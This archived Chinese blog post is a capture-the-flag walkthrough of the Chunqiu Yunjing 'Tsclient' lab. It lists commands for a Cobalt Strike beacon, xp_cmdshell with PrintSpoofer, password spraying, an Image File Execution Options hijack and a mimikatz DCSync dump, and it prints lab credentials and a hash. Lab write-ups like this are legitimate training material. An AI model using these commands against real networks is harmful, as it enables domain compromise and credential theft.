---
title: 春秋云镜-Tsclient
author: Saofe1a
blog_name: Hexo
blog_url: https://saofeia.github.io/
source_url: https://saofeia.github.io/2025/05/09/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Tsclient
published_at: '2025-05-09'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Hexo Theme Redefine
summary: MDUT只用来上传文件就好了，执行命令这工具是真的逆天 Navicat拿mssql的shellNavicat连接用cs连接，服务端用vps，客户端开在kalivps进入到cs4.0目录执行./teamserver kali地址
  20050205kali进入cs4.0目录打开终端执行java -Dfile.encodin...
license: 版权归原作者所有
content_hash: sha256:f08ae3115ff222bcc1607109b5f0625593330c00681159706ffb60b2b1eb4fef
---

> **原文标题**：春秋云镜-Tsclient
> **作者 / 博客**：Saofe1a（[Hexo](https://saofeia.github.io/)）
> **原文链接**：<https://saofeia.github.io/2025/05/09/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Tsclient>
> **发布日期**：2025-05-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

MDUT只用来上传文件就好了，执行命令这工具是真的逆天

# Navicat拿mssql的shell

![](./images/01.webp)

Navicat连接

![](./images/02.webp)

用cs连接，服务端用vps，客户端开在kali
vps进入到cs4.0目录执行`./teamserver kali地址 20050205`
kali进入cs4.0目录打开终端执行`java -Dfile.encoding=UTF-8 -javaagent:CobaltStrikeCN.jar -XX:ParallelGCThreads=4 -XX:+AggressiveHeap -XX:+UseParallelGC -jar cobaltstrike.jar`
用cs建一个监听器，上传到靶机中，也就是artifact.exe
[黑客必备利器：如何在系统上安装和使用 CobaltStrike（简称：CS）-CSDN博客](file:///C:/Users/Geng/Desktop/%E7%9F%A5%E8%AF%86%E5%BA%93/%E9%BB%91%E5%AE%A2%E5%BF%85%E5%A4%87%E5%88%A9%E5%99%A8%EF%BC%9A%E5%A6%82%E4%BD%95%E5%9C%A8%E7%B3%BB%E7%BB%9F%E4%B8%8A%E5%AE%89%E8%A3%85%E5%92%8C%E4%BD%BF%E7%94%A8%20CobaltStrike%EF%BC%88%E7%AE%80%E7%A7%B0%EF%BC%9ACS%EF%BC%89-CSDN%E5%8D%9A%E5%AE%A2.html)
[春秋云镜-Tsclient](https://mashiro726.github.io/2025/02/11/Tsclient/#flag2)
上传PrintSpoofer64.exe提权，在Navicat运行它，我们在cs上面就可以接受到会话了
`exec master..xp_cmdshell 'C:/Users/Public/PrintSpoofer64.exe -c C:/Users/Public/artifact.exe';`

![](./images/03.webp)

右键选择会话再选择sleep将其改为0，不然执行任务太慢了
`shell type C:\Users\Administrator\flag\flag01.txt`

![](./images/04.webp)

# 用户进程注入，读共享文件

查看在线用户`shell quser || qwinst`

![](./images/05.webp)

![](./images/06.webp)

成功上线用户John
用John查看共享资源 `shell net use` 发现它通过tsclient挂载了C盘，去列目录发现有一个credential.txt文件，`credential.txt` 文件通常用于存储Git操作中的登录用户名和密码，用type命令去读取它

![](./images/07.webp)

拿到一套账密，并提示打映像劫持

```iseeu
xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#
```

# frp内网穿透

[春秋云境Initial详解](https://9anux.org/2024/08/01/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83Initial%E8%AF%A6%E8%A7%A3/#flag1)
[frp 内网穿透 多系统 多模式（详细+多个应用）_frpc-CSDN博客](https://blog.csdn.net/ziqibit/article/details/129500116)

# 喷洒密码，修改密码

`proxychains crackmapexec smb 172.22.8.1/24 -u Aldrich -p 'Ald@rLMWuy7Z!#' -d xiaorang.lab 2>/dev/null`

![](./images/08.webp)

提示STATUS_PASSWORD_EXPIRED也就是密码过期了，需要使用smbpasswd进行修改密码
`proxychains python smbpasswd.py xiaorang.lab/Aldrich:'Ald@rLMWuy7Z!#'@172.22.8.15 -newpass '1234!@#$qwer'`

# RDP远程桌面连接

测出来只有172.22.8.46可以连接
`proxychains4 rdesktop 172.22.8.46 -u Aldrich -d xiaorang.lab -p '1234!@#$qwer' -r disk:share=/home/kali/Desktop/tmp`

# 映像劫持提权

用放大镜提权
`REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"`

![](./images/09.webp)

开始->锁定

![](./images/10.webp)

![](./images/11.webp)

# DCSync 导出域内哈希

上传了这个奇异果标志的

![](./images/12.webp)

回到放大镜提权的命令行
`mimikatz.exe "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit`
拿到Administrator的哈希2c9d81bdcf3ec8b1def10328a7cc2f08

![](./images/13.webp)
